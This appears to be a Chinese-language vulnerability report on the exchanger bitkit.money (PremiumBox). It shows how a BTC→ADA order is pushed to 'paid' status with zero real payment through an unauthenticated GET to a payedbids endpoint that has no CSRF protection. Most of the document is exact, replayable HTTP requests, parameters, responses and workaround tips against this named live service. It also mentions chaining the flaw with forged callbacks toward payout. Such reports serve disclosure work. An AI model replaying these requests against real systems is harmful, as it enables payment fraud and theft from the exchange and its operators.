# bitkit.money（PremiumBox）BTC→ADA 方向：零真实付款把订单推进到 bstatus_payed（crypto 方向不落 coldnew 卡验证门）

## 1. 结论

`direction_id=3273`（BTC→ADA）的自控单在 `confirm_bid` 之后**不进入 `coldnew`**（法币方向 1549 会落 `coldnew` 强制新卡验证），而直接停在 `bstatus_new`；
随后一条**纯 GET**：

```
GET /premium_site_action-payedbids.html?meth=post&yid=<YID>&ynd=0&lang=ru&hash=<HASH>
```

即把订单推到 `bstatus_payed`（「Получено подтверждение об оплате от клиента」）。

服务端**不校验链上到账、不校验付款方、不校验任何 txid**，仅凭客户端一句「我付了」即改状态；该写动作是 GET 链接、hash 只在 query、无 nonce / 无 CSRF token。

## 2. 前置条件（缺一不可）

1. **零账号**：全新匿名会话 `GET /exchange-btc-to-ada/` 取同会话 `yid`（页面内明文，形如 `yid=<12 hex>`），同时下发 `PHPSESSID` / `premium_session_id` / `site_locale`。
2. **验证码**：`captcha_sci` 为 6 图数字选择题，OCR 后服务端直接接受。
3. **一张自控单**：
   ```
   POST /premium_site_action-create_bid.html?meth=post&yid=<YID>&ynd=0&lang=ru
   Content-Type: application/x-www-form-urlencoded
   X-Requested-With: XMLHttpRequest

   direction_id=3273&sum1=0.00065000&account2=<自控 Cardano 地址>&cf6=probe@example.com&cf9=@probe&not_check_data=1&captcha_sci=<答案>
   ```
   收款地址**零校验**，可填无对应私钥的随机 bech32。命中返回 `status_code=0` 与 `url=.../hst_<HASH>/`。
4. **写动作的唯一门禁**是建单同会话的 `premium_session_id` cookie；换成旧值会被判「Вы не можете управлять заявкой с другого браузера」。
5. 客户端直连（平台 mitm 代理对本目标恒 502），串行 ≥1.6s；只动自控单与自控地址。

## 3. 复现步骤（串行，每步留证）

### 3.1 建立匿名会话并取 yid

```http
GET /exchange-btc-to-ada/ HTTP/2
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

→ 200 / ~107KB，页面内 `yid=<12 hex>`；响应下发 `PHPSESSID` / `premium_session_id`。

### 3.2 建自控单

```http
POST /premium_site_action-create_bid.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/2
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

direction_id=3273&sum1=0.00065000&account2=<BECH32_ADDR>&cf6=probe%40example.com&cf9=%40probe&not_check_data=1&captcha_sci=<ANSWER>
```

→ 200 / 1443B：
```json
{"status":"success","status_code":0,"status_text":"Ваша заявка успешно создана","error_fields":[],"url":"https://<target>/hst_<HASH>/"}
```

### 3.3 基线读状态

**必须 POST，且 body 键名是 `hashed`**：

```http
POST /premium_site_action-refresh_status_bids.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/2
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

hashed=<HASH>
```

→ 200 / 5617B（JSON 包 HTML，初始态）。
> 坑：该端点 GET 恒 405 `only_post`；body 里写 `hash=` 回 59B 空 html。

### 3.4 confirm_bid

```http
POST /premium_site_action-confirm_bid.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/2
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

hash=<HASH>&check_rule=1
```

→ 200 / 178B `{"status":"success","status_code":0,...}`（未被判「другого браузера」）。

### 3.5 ★关键分叉判据：crypto 方向停在 bstatus_new

回读 `refresh_status_bids`（body `hashed=<HASH>`）→ 200 / 5725B：

```html
<span class="block_status_bids bstatus_new">Принята, ожидает оплаты клиентом</span>
```

`GET /hst_<HASH>/` → 200 / 59157B，同状态。
**未出现 `coldnew`** —— 与法币方向 `direction 1549`（confirm 即 `coldnew` 强制新卡验证）形成明确分叉。

### 3.6 纯 GET 触发状态写

```http
GET /premium_site_action-payedbids.html?meth=post&yid=<YID>&ynd=0&lang=ru&hash=<HASH> HTTP/2
X-Requested-With: XMLHttpRequest
Referer: https://<target>/hst_<HASH>/
```

→ **HTTP 302**，`Location: https://<target>/hst_<HASH>/`，body 0B。
（`meth=post` 只是 query 参数，实际方法是 GET；不带 Referer/Origin/XHR 同样可用。）

### 3.7 回读确认 bstatus_payed

```http
POST /premium_site_action-refresh_status_bids.html?meth=post&yid=<YID>&ynd=0&lang=ru

hashed=<HASH>
```

→ 200 / 3101B：

```html
<span class="block_status_bids bstatus_payed">Получено подтверждение об оплате от клиента</span>
<div class="block_instruction st_payed"><p>Подтверждение оплаты принято.<br/>Ваша заявка проверяется оператором.</p>
```

`GET /hst_<HASH>/` → 200 / 56766B 同状态；「Я оплатил」按钮消失。全程**零真实付款**。

### 3.8 边界验证：touap_cron 不是派发入口（重要，避免误判升级）

```http
GET /cron-touap_cron.html?hcron=zzq HTTP/2
Host: <target>
（全新匿名会话，无任何 Cookie）
```

→ 200 / 18B「Выполнено」，说明函数确实被调用。但 cron 前后 `/hst_<HASH>/` 页面 unified diff 仅 3 处时间戳/CF 邮箱混淆差异，业务字段零变化；全页 grep `touap/frozen_date/ap_status/payout/txid` 全 False。

源码 `plugin/merchants/timeout_ap.php:123` 的 SELECT 带：

```sql
WHERE touap_date != '0000-00-00 00:00:00'
```

新单 `touap_date` 为零值，**永不入集** ⇒ `touap_cron` 是「重试已冻结单」通道，不是「给新付款单打款」通道。

## 4. 为什么这是不可绕过的可伪造输入点

- 服务端不校验链上到账、不校验付款方、不校验任何 txid —— 仅凭客户端一句「我付了」即改状态；
- 写动作是纯 GET 链接、query 里带 hash、无 nonce / 无 CSRF token ⇒ 暴露面就是一个可被 CSRF / DNS 劫持 / 日志泄露触发的裸链接；
- `payedbids` 的 hash **只从 query 读**：body 传 `hash=` 或 `hashed=` 均回 426B「Заявка не существует」（与 refresh 端点键名相反，是常见假阴性来源）。

## 5. 影响边界（必须与影响同列）

- 停在 `payed` **不再自动前进**：页面明写「正由操作员审核」，后续 `realpay`/派发需 operator 动作；
- 本轮**未产生任何实际资金下发、无 txid 可固定**；
- 但该缺陷让 crypto 方向订单可无摩擦地直接进入 operator 审核/派发域；叠加同站已确认的空 ALT 回调链（可自算签名把单推到 `realpay`），`realpay` 这一环不再依赖真实商户回调。

## 6. 与既有条目的关系（增量在哪）

- **fiat 方向（direction 1549）**：`confirm` 后落 `coldnew` 强制新卡验证 —— 本条证明该缺陷在**加密货币方向同样成立，且少了 fiat 侧唯一的 `coldnew` 卡验证门**；
- **同站 canceledbids**：同属 `premium_site_action-*` 动作族的「纯 GET 写状态 + 无 CSRF token」，但那条是取消终态（csrf 视角），本条是**伪造付款推进**（支付校验缺失视角），利用点与影响不同，不重复；
- **同站 create_bid**：匿名建单/自助注册链见 `bitkit` create_bid 条目，本条以其为前置。

## 7. 证伪条件

若出现以下任一，则本条结论不成立：

- (a) `confirm` 后回读为 `coldnew`；
- (b) `payedbids` 返回 426B「Заявка не существует」或 `refresh` 仍为 `bstatus_new`；
- (c) `/hst_` 页面出现 `touap_date` / 预计打款日期 / txid 任一。

本轮三项均未出现。

## 8. 常见坑

1. **读状态用错方法/键名**：GET 恒 405 `only_post`；`refresh` 用 `hashed=`，`payedbids`/`confirm_bid` 用 `hash=`。
2. **换会话**：写动作绑定建单同会话 `premium_session_id`，换旧值即「другого браузера」。
3. **走代理**：平台 mitm 代理对本目标恒 502，必须 `--noproxy '*'` / `trust_env=False`。
4. **把 cron 当派发入口**：`touap_cron` 对零值 `touap_date` 的新单永不入选，回读到「Выполнено」不代表有业务副作用。
5. **把 302 当失败**：`payedbids` 命中是 302 跳回订单页，必须回读 `refresh` 才算证据。